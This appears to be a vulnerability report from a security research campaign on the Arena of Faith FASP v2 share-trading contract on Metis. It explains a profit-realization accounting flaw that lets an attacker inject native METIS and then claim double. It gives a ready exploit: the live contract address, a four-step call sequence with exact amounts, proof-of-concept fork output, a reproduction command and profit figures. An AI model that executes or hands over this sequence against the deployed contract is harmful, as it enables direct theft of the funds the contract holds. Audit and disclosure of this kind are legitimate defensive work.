# Arena of Faith — FASP v2 share-profit inflation drains native METIS

## Summary

`FASPforFrontEndInterface` (`0x55Bfdeafb30B54eeEa5783189df5F74268753007`, Metis / chainId 1088) is a
friend.tech-style share-trading contract with an added `injectProfits` / `claimProfits` accounting layer.
`injectProfits` credits a per-share "profit beacon height" using the current `sharesSupply`, while
`claimProfits` pays `(beaconHeight - realizedHeight) * sharesBalance`. `buyShares`/`sellShares` auto-realize
only tokens listed in the owner-controlled `autoRealizeProfitsTokenList`.

The list at the audited block contains only BRT, 0xA3e6…, BRT_A, BRT_I and WMETIS. It does **not** contain the
Metis native-token ERC20 predeploy (`MVM_Coinbase`, `0xDeadDeAddeAddEAddeadDEaDDEAdDeaDDeAD0000`, symbol
`Metis`), whose `balanceOf` equals the account's native METIS balance. Because 0xDead is not auto-realized,
an attacker can inject a small profit while holding one share, buy a second share (which skips realizing the
0xDead profit), and then `claimProfits` at twice the credited height. That pays `2A` from the contract's
native METIS balance against `A` injected — draining the contract's entire native reserve.

- **Bug class:** share/profit accounting — missing realization before share-balance increase for an arbitrary
  `profitsSubject`; the realization loop is not token-universal.
- **Track:** Farm, Leverage & Liquidity (`farm-leverage`), classes `U-03`, `U-05`, `U-07`, `U-09`,
  `FARM-15`; also `FARM-01`/`FARM-02` sharing.
- **Severity:** High (direct loss of all native value held by the share-trading contract; ~4.83 METIS).

## Deployments / evidence

| Role | Address | Evidence |
|---|---|---|
| Vulnerable FASP v2 | `0x55Bfdeafb30B54eeEa5783189df5F74268753007` | Verified source `FASPforFrontEndInterface` on Metis Blockscout; creator `0x546063d50190A2a00069Bbb184607C4E062817DE`, creation tx `0x4148a9c655b1c5b27efcc6398319e50f402c3dc20877406125b87b17729f3960`; frontend bundle `aof.global/assets/index-CrxI_8tE.js` references this address (`$o`) for buyShares/sellShares/injectProfits/claimProfits; codehash `0x3ac41ce144fef1b084153d1c1077e78646fdee871a858ecd702187b6dbba7602` |
| Native METIS ERC20 view | `0xDeadDeAddeAddEaddeadDEaDDEAdDeaDDeAD0000` | Verified `MVM_Coinbase` (Metis Token, 18 dp) on Metis Blockscout; `balanceOf(0x55Bfde…) = 4,831,240,000,000,000,000` and `eth_getBalance(0x55Bfde…) = 4,831,240,000,000,000,000` at block 23579049; `eth_call` `transfer` from FASP succeeds |
| FASP v1 (older, empty) | `0xb25A8681a08D42Bf1c33E55bC17943A79ea9fd40` | creator `0x696448…`; zero native and zero 0xDead balance |
| FASP v2 owner / protocol fee destination | `0x546063…8717DE` / `0x7C8B426fABE5da7f288Cb24797da3CE2b51ecEAd` | `owner()`, `protocolFeeDestination()` at block 23579049 |

Value at block **23579049** (pinned): FASP v2 holds `4,831,240,000,000,000,000` wei of 0xDead/native METIS.
The same address holds no BRT tokens beyond the accounted auto-list tokens; no other protocol contract on Metis
holds a material native balance besides FarmForAOF (`33.858…` METIS), which is a separate settlement contract.

## Root cause (source lines)

`FASP_v2.sol` (verified source at `work/arena-of-faith/raw/FASP_v2.sol`):

1. `autoRealizeProfitsTokenList` is a fixed list of 5 tokens:
   `getProfitsTokenList()` returns `[0x7dd5…, 0xA3e6…, 0xc5c4…, 0x6EcD…, 0x75cb…]`.
2. `buyShares` / `sellShares` call
   `_realizeProfitsTokenListOfShareSubject(msg.sender, sharesSubject)` **before** changing
   `sharesBalance`. This loops only over `autoRealizeProfitsTokenList`.
3. `injectProfits(profitsSubject, sharesSubjects[], profitsAmounts[])` is permissionless and accepts any
   ERC-20 `profitsSubject`. While supply is 1 it does:
   `sharesSubjectToProfitsSubjectToBeaconHeight[subject][profitsSubject] += amount / sharesSupply[subject]`.
4. Because `0xDead…` is absent from the auto-realize list, a subsequent `buyShares` increases the attacker's
   `sharesBalance` without updating
   `playerToSharesSubjectToProfitsSubjectToRealizedHeight[player][subject][0xDead]`.
5. `claimProfits(player, sharesSubject, 0xDead)` calls `realizeProfits`, which computes
   `(beaconHeight - 0) * sharesBalance` and transfers that many 0xDead units (native METIS) to `player`.
   With balance 2 after one extra share and beacon height `A`, this is `2A`.

## Exploit path (4 calls)

Let `B0 = 4,831,240,000,000,000,000` wei (FASP's native/0xDead balance), `attacker` an unprivileged EOA with
`~4.84` METIS.

1. `buyShares(attacker, 1)` with `msg.value = 0`. First share price is 0 (`getPrice(0,1) = 0`), so
   `sharesSupply[attacker] = 1`, `sharesBalance[attacker][attacker] = 1`.
2. `approve(FASP, type(uint256).max)` on 0xDead, then
   `injectProfits(0xDead, [attacker], [A])` with `A = B0 - 1 = 4,831,239,999,999,999,999`.
   This credits `beaconHeight[attacker][0xDead] = A` and transfers `A` wei of 0xDead/native METIS into FASP.
3. `buyShares(attacker, 1)` with `msg.value = getBuyPriceAfterFee(attacker, 1) = 6,562,500,000,000,000`
   (denominatorOfPrice is 160 at the pinned block: price = `62,500,000,000,000`, protocol fee 2%,
   subject fee 3%). Auto-realize skips 0xDead. Now supply = 2 and attacker's share balance = 2.
4. `claimProfits(attacker, attacker, 0xDead)`:
   `unrealized = A * 2 = 9,662,479,999,999,999,998`; transfers `2A` 0xDead from FASP to attacker.
   FASP's 0xDead balance after injection+claim is `B0 + A - 2A = 1` wei; attacker paid `A` in and received
   `2A`, plus paid `6,375,000,000,000,000` wei net native for the second share.

### Foundry fork PoC result (Metis block 23579049)

`work/arena-of-faith/poc/src/AOFExploit.t.sol` — `forge test --match-test testExploit -vv`:
- `FASP native before: 4831240000000000000`
- `0xDead balanceOf(FASP) before: 4831240000000000000`
- `attacker 0xDead balance before: 45997997863067936552000`
- `supply after first share: 1`, `price2: 6250000000000000`, `cost2: 6562500000000000`
- `injected A: 4831239999999999999`
- `H = getUnrealizedProfitsOf(attacker, attacker, 0xDead) after inject: 4831239999999999999`
- `supply after second share: 2`, `attacker share balance: 2`
- `unrealized after buy (0xDead): 9662479999999999998`
- `attacker 0xDead balance after claim: 46002829103067936551999` (+4,831,239,999,999,999,999 vs before)
- `0xDead balanceOf(FASP) after: 1` (drained to 1 wei)
- attacker net native cost for the buy leg: `6,375,000,000,000,000` wei (after subject-fee refund)

Note: Foundry's fork executes 0xDead as an ordinary ERC-20 storage contract; on Metis the MVM_Coinbase
predeploy keeps its ERC-20 balance equal to native METIS (verified at the pinned block). The accounting attack
is identical under either representation; the attacker ends with `+A` of 0xDead/METIS and FASP with `1` wei.

## Economics

- Profit in Metis: `A - netBuyCost = 4,831,239,999,999,999,999 - 6,375,000,000,000,000 =
  4,824,864,999,999,999,999` wei = **~4.824865 METIS**.
- Implied METIS price at the DefiLlama snapshot: `57.3983474 USD / 33.85826165 METIS = $1.69525/METIS`
  → **~$8.18** net; gas on Metis is negligible. Positive net; no flash loan needed.
- Capital required: `A + cost2` ≈ 4.8378 METIS, returned in the same transaction sequence (`claimProfits`
  returns `2A`), so the gate is merely possessing ~4.84 METIS.

## Reproduction

```
cd research/campaigns/remaining-defi-categories/waves/wave_22/work/arena-of-faith/poc
ARC_FORK_URL=https://andromeda.metis.io/?owner=1088 forge test --match-test testExploit -vv
```
(The pinned block 23579049 is set in `AOFExploit.t.sol`.) The test uses top unprivileged Metis holder
`0xECf01D16C9E86F61417127692f190239F20b5065` only as a funded fork account; any address with ≥ `A + cost2`
METIS can execute the same sequence.

## Risks / caveats

- If the owner calls `updateAutoRealizeProfitsTokenList` to include `0xDead…` (or removes `claimProfits`'
  arbitrary `profitsSubject`), the share-inflation leg is mitigated. At the pinned block and at the latest
  observed block the list excludes 0xDead.
- The owner can also change `denominatorOfPrice` (currently 160, not the source default 16000) and fee
  percentages; the attack adapts to any positive denominator/fee values because `A` is chosen from `B0`.
- The FASP clones on Ethereum (`0xe1853C…`) and BNB (`0x975ECB…`) have zero native balance at the checked
  blocks; the same code family is present and should be checked for other unlisted profit tokens if they
  receive value.
- No privileged role, signature, admin call or external protocol is needed.
